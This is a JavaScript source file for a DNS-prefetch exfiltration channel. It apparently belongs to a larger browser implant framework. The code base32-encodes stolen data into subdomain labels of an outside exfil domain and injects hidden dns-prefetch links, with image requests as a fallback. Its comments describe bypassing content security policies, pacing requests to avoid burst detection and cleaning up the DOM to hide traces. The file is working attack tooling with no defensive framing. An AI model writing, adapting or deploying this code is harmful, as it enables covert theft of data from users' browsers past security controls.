/**
 * dns_exfil.js - DNS prefetch exfiltration channel.
 * Send-only (no receive). Encodes data into subdomain labels
 * via <link rel="dns-prefetch"> elements. Bypasses content
 * security policies that block fetch/XHR but allow DNS resolution.
 *
 * Data flow: payload -> encrypt -> base32 encode -> split into
 * labels (max 63 chars each) -> {label}.{seq}.{sid}.{domain}
 *
 * Inherits AES-GCM encryption from Channel base.
 */

class DNSChannel extends Channel {
  constructor(exfilDomain, sessionId, opts = {}) {
    super(opts);
    this._domain = exfilDomain;
    this._sessionId = sessionId || this._genShortId();
    this._seqNum = 0;

    // Max label length per DNS spec
    this._maxLabel = opts.maxLabel || 63;
    // Max total hostname length
    this._maxHostname = opts.maxHostname || 253;
    // Delay between DNS prefetch injections (ms)
    this._injectDelay = opts.injectDelay || 50;
    // Cleanup created elements after this delay
    this._cleanupDelay = opts.cleanupDelay || 5000;
  }

  async connect() {
    this._connected = true;
    this._flushQueue();
  }

  /**
   * DNS channel is send-only. Receive is not supported.
   * Incoming messages must come via another channel.
   */
  onMessage(callback) {
    // no-op: DNS prefetch is exfil-only
  }

  /**
   * Transmit payload via DNS prefetch link elements.
   */
  async _transmit(payload) {
    const encoded = this._encodePayload(payload);
    const chunks = this._chunkData(encoded);
    const seq = this._seqNum++;
    const totalParts = chunks.length;

    for (let i = 0; i < chunks.length; i++) {
      const hostname = this._buildHostname(chunks[i], seq, i, totalParts);
      this._injectPrefetch(hostname);

      // Small delay between injections to avoid burst detection
      if (i < chunks.length - 1) {
        await this._sleep(this._injectDelay);
      }
    }
  }

  /**
   * Encode payload to base32 (DNS-safe, case-insensitive).
   */
  _encodePayload(payload) {
    let bytes;
    if (payload instanceof ArrayBuffer) {
      bytes = new Uint8Array(payload);
    } else if (payload instanceof Uint8Array) {
      bytes = payload;
    } else {
      bytes = new TextEncoder().encode(typeof payload === 'string' ? payload : JSON.stringify(payload));
    }
    return this._base32Encode(bytes);
  }

  /**
   * RFC 4648 base32 encoding (lowercase, no padding).
   */
  _base32Encode(bytes) {
    const alphabet = 'abcdefghijklmnopqrstuvwxyz234567';
    let result = '';
    let bits = 0;
    let value = 0;

    for (let i = 0; i < bytes.length; i++) {
      value = (value << 8) | bytes[i];
      bits += 8;
      while (bits >= 5) {
        bits -= 5;
        result += alphabet[(value >>> bits) & 0x1f];
      }
    }
    if (bits > 0) {
      result += alphabet[(value << (5 - bits)) & 0x1f];
    }
    return result;
  }

  /**
   * Split encoded data into DNS-label-safe chunks.
   * Each chunk must be <= 63 characters.
   */
  _chunkData(encoded) {
    // Reserve space for metadata labels: .{seq}.{part}.{total}.{sid}.{domain}
    const metaLen = String(this._seqNum).length + 10 + this._sessionId.length + this._domain.length + 5;
    const availLen = Math.min(this._maxLabel, this._maxHostname - metaLen);
    const chunkSize = Math.max(10, availLen);

    const chunks = [];
    for (let i = 0; i < encoded.length; i += chunkSize) {
      chunks.push(encoded.slice(i, i + chunkSize));
    }
    return chunks.length > 0 ? chunks : ['empty'];
  }

  /**
   * Build the full hostname for a DNS prefetch.
   * Format: {data}.{seq}-{part}-{total}.{sid}.{domain}
   */
  _buildHostname(chunk, seq, part, total) {
    return chunk + '.' + seq + '-' + part + '-' + total + '.' + this._sessionId + '.' + this._domain;
  }

  /**
   * Inject a <link rel="dns-prefetch"> element to trigger DNS resolution.
   */
  _injectPrefetch(hostname) {
    try {
      const link = document.createElement('link');
      link.rel = 'dns-prefetch';
      link.href = '//' + hostname;

      // Use head if available, otherwise documentElement
      const parent = document.head || document.documentElement;
      parent.appendChild(link);

      // Clean up after resolution to reduce DOM footprint
      setTimeout(() => {
        try { link.remove(); } catch (_) {}
      }, this._cleanupDelay);
    } catch (_) {
      // Fallback: try image-based DNS trigger
      this._imgFallback(hostname);
    }
  }

  /**
   * Fallback: trigger DNS via a broken image request.
   * More detectable, but works when link injection fails.
   */
  _imgFallback(hostname) {
    try {
      const img = new Image();
      img.style.display = 'none';
      img.src = 'http://' + hostname + '/' + Math.random().toString(36).slice(2, 6) + '.gif';
      // The request will fail, but DNS resolution still happens
      setTimeout(() => { img.src = ''; }, this._cleanupDelay);
    } catch (_) {}
  }

  _genShortId() {
    const arr = new Uint8Array(4);
    crypto.getRandomValues(arr);
    return Array.from(arr, b => b.toString(16).padStart(2, '0')).join('');
  }

  _sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
  }

  disconnect() {
    super.disconnect();
  }

  clearSensitiveData() {
    this._encKey = null;
    this._sessionId = null;
    this._queue.length = 0;
    this._seqNum = 0;
  }
}

if (typeof module !== 'undefined' && module.exports) {
  module.exports = DNSChannel;
}
